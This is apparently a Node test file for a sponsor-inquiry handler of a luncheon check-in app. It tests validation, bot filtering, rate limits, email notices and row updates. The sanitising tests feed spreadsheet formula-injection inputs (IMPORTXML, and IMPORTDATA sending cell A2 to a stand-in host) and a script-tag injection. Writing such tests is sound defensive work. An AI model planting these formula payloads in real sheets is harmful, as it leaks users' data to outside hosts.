import test from 'node:test';
import assert from 'node:assert/strict';
import { FakeSpreadsheet, makeServices, loadGs } from './fakes.mjs';
import crypto from 'node:crypto';

const SP = ['Received', 'Company', 'Contact', 'Email', 'Phone', 'Luncheon', 'Event ID', 'Status', 'Amount', 'Logo', 'Notes', 'Thanked', 'Sponsor ID', 'Invoice ID'];
const C = Object.fromEntries(SP.map((h, i) => [h, i]));
export function world(tabs = {}, opts = {}) {
  const ss = new FakeSpreadsheet(tabs);
  const s = makeServices(ss, opts);
  const gs = loadGs(['checkin.gs'], s.g);
  const post = b => JSON.parse(gs.doPost({ postData: { contents: JSON.stringify({ el: 5000, ...b }) } }).s);   // el: the form was open 5 s
  const rows = () => (ss.getSheetByName('Sponsors') || { rows: [] }).rows;
  return { ss, gs, s, log: s.log, opts, post, rows };
}
const ago = min => new Date(Date.now() - min * 60000);
const inq = (o = {}) => Object.assign({ op: 'sp-inquire', name: 'Pat Ray', company: 'Ray Engineering', email: 'Pat@Ray.com', phone: '775-555-0100', eventId: 'EV2', eventName: 'January Luncheon', message: 'We would like to sponsor.' }, o);

test('sponsor inquiry: an Inquiry row on Sponsors and an email to the sponsor contact', () => {
  const w = world();
  assert.deepEqual(w.post(inq()), { ok: true });
  assert.deepEqual(w.rows()[0], SP);
  const r = w.rows()[1];
  assert.equal(Object.prototype.toString.call(r[C.Received]), '[object Date]');
  assert.deepEqual([r[C.Company], r[C.Contact], r[C.Email], r[C.Phone], r[C.Luncheon], r[C['Event ID']], r[C.Status], r[C.Notes]],
    ['Ray Engineering', 'Pat Ray', 'pat@ray.com', '775-555-0100', 'January Luncheon', 'EV2', 'Inquiry', 'We would like to sponsor.']);
  assert.equal(w.log.sent.length, 1);
  const m = w.log.sent[0];
  assert.equal(m.to, 'frankie.vigil@wilson-engineers.com', 'default sponsor contact');
  assert.equal(m.replyTo, 'pat@ray.com');
  assert.match(m.subject, /Sponsor inquiry: Ray Engineering/);
  assert.match(m.body, /Pat Ray[\s\S]*pat@ray\.com[\s\S]*775-555-0100[\s\S]*January Luncheon[\s\S]*We would like to sponsor/);
  assert.match(m.body, /Sponsors List Sheet/);
});

test('the sponsor contact is a script property', () => {
  const w = world({}, { props: { SPONSOR_EMAIL: 'new.contact@x.com' } });
  w.post(inq());
  assert.equal(w.log.sent[0].to, 'new.contact@x.com');
});

test('sponsor inquiry needs name, company and a real email; the hidden field drops bots', () => {
  const w = world();
  assert.deepEqual(w.post(inq({ email: 'nope' })), { ok: false, error: 'email' });
  assert.deepEqual(w.post(inq({ name: ' ' })), { ok: false, error: 'name' });
  assert.deepEqual(w.post(inq({ company: '' })), { ok: false, error: 'company' });
  assert.deepEqual(w.post(inq({ website: 'x' })), { ok: true });
  assert.equal(w.log.sent.length, 0);
  assert.equal(w.rows().length <= 1, true);
});

test('sponsor inquiry text cannot become formulas or markup, and is length-limited', () => {
  const w = world();
  w.post(inq({ company: '=IMPORTXML("http://x")', message: '<script>x</script>' + 'a'.repeat(3000) }));
  const r = w.rows()[1];
  assert.equal(r[C.Company][0], "'");
  assert.doesNotMatch(r[C.Notes], /[<>]/);
  assert.ok(r[C.Notes].length <= 1000);
  assert.doesNotMatch(w.log.sent[0].htmlBody || '', /<script>/);
});

test('sponsor Event ID keeps only letters and digits (no formula can get in)', () => {
  const w = world();
  w.post(inq({ eventId: '=IMPORTDATA("https://x/?"&A2)' }));
  assert.equal(w.rows()[1][C['Event ID']], 'IMPORTDATAhttpsxA2');
  w.post(inq({ email: 'b@x.com', eventId: 'ABC-123_x' }));
  assert.equal(w.rows()[2][C['Event ID']], 'ABC123x');
});

test('sponsor inquiry: too fast or no form time is dropped quietly', () => {
  const w = world();
  assert.deepEqual(w.post(inq({ el: 500 })), { ok: true });
  assert.deepEqual(w.post(inq({ el: undefined })), { ok: true });
  assert.equal(w.log.sent.length, 0);
  assert.equal(w.rows().length <= 1, true);
});

test('one inquiry per address every 10 minutes; a daily cap on sponsor emails', () => {
  const w = world();
  w.post(inq()); w.post(inq());
  assert.equal(w.rows().length, 2); assert.equal(w.log.sent.length, 1);
  w.rows()[1][C.Received] = ago(11);
  w.post(inq());
  assert.equal(w.rows().length, 3);
  const x = world();
  for (let i = 0; i < 35; i++) x.post(inq({ email: 'p' + i + '@x.com' }));
  assert.equal(x.log.sent.length, 30);
  assert.deepEqual(x.post(inq({ email: 'late@x.com' })), { ok: false, error: 'busy' });
});

test('sp-list (passphrase only): confirmed, paid and thanked sponsors per luncheon, for the tents', () => {
  const row = (company, ev, status) => { const r = SP.map(() => ''); r[C.Company] = company; r[C['Event ID']] = ev; r[C.Status] = status; return r; };
  const w = world({ Sponsors: [SP, row('Ray Engineering', 'EV2', 'Paid'), row("'=Odd Co", 'EV2', 'Confirmed'), row('Maybe Inc', 'EV2', 'Inquiry'),
    row('No Thanks LLC', 'EV2', 'Declined'), row('Old Co', 'EV1', 'Thanked'), row('Loose Co', '', 'Paid')] }, { props: { ATTENDEES_PASSPHRASE: 'pw' } });
  assert.deepEqual(w.post({ op: 'sp-list' }), { ok: false, error: 'key' });
  const key = crypto.createHash('sha256').update('apwa-checkin:pw').digest('hex');
  assert.deepEqual(w.post({ op: 'sp-list', key }), { ok: true, sponsors: { EV2: ['Ray Engineering', '=Odd Co'], EV1: ['Old Co'] } });
  w.rows()[1][C.Logo] = 'https://apwann.org/api/public/logos/ray.png?v=1';
  w.rows()[2][C.Logo] = 'Received by email';
  assert.deepEqual(w.post({ op: 'sp-list', key }).sponsors.EV2, [{ name: 'Ray Engineering', logoUrl: 'https://apwann.org/api/public/logos/ray.png?v=1' }, '=Odd Co']);
});

test('a corrected inquiry for the same luncheon updates its row; another luncheon is added; both are emailed', () => {
  const w = world();
  w.post(inq());
  assert.deepEqual(w.post(inq({ phone: '775-555-0199', message: 'Wrong phone before.' })), { ok: true });
  assert.equal(w.rows().length, 2);
  assert.deepEqual([w.rows()[1][C.Phone], w.rows()[1][C.Notes], w.rows()[1][C.Status]], ['775-555-0199', 'Wrong phone before.', 'Inquiry']);
  assert.equal(w.log.sent.length, 2);
  assert.doesNotMatch(w.log.sent[0].body, /corrects it/);
  assert.match(w.log.sent[1].body, /775-555-0199[\s\S]*corrects it or adds to it/);
  w.post(inq({ eventId: 'EV3', eventName: 'February Luncheon' }));
  assert.equal(w.rows().length, 3);
  assert.equal(w.rows()[2][C['Event ID']], 'EV3');
  // Once the board has acted on the row it is not rewritten.
  w.rows()[1][C.Status] = 'Confirmed';
  w.post(inq({ phone: '1' }));
  assert.equal(w.rows()[1][C.Phone], '775-555-0199');
  assert.equal(w.rows().length, 4);
});

test('a sponsor inquiry is kept when the contact cannot be emailed, and the row says so', () => {
  const w = world();
  w.s.g.MailApp.sendEmail = () => { throw new Error('quota'); };
  assert.deepEqual(w.post(inq()), { ok: true });
  assert.equal(w.rows()[1][C.Notes], 'We would like to sponsor. | Sponsor contact was not emailed');
});
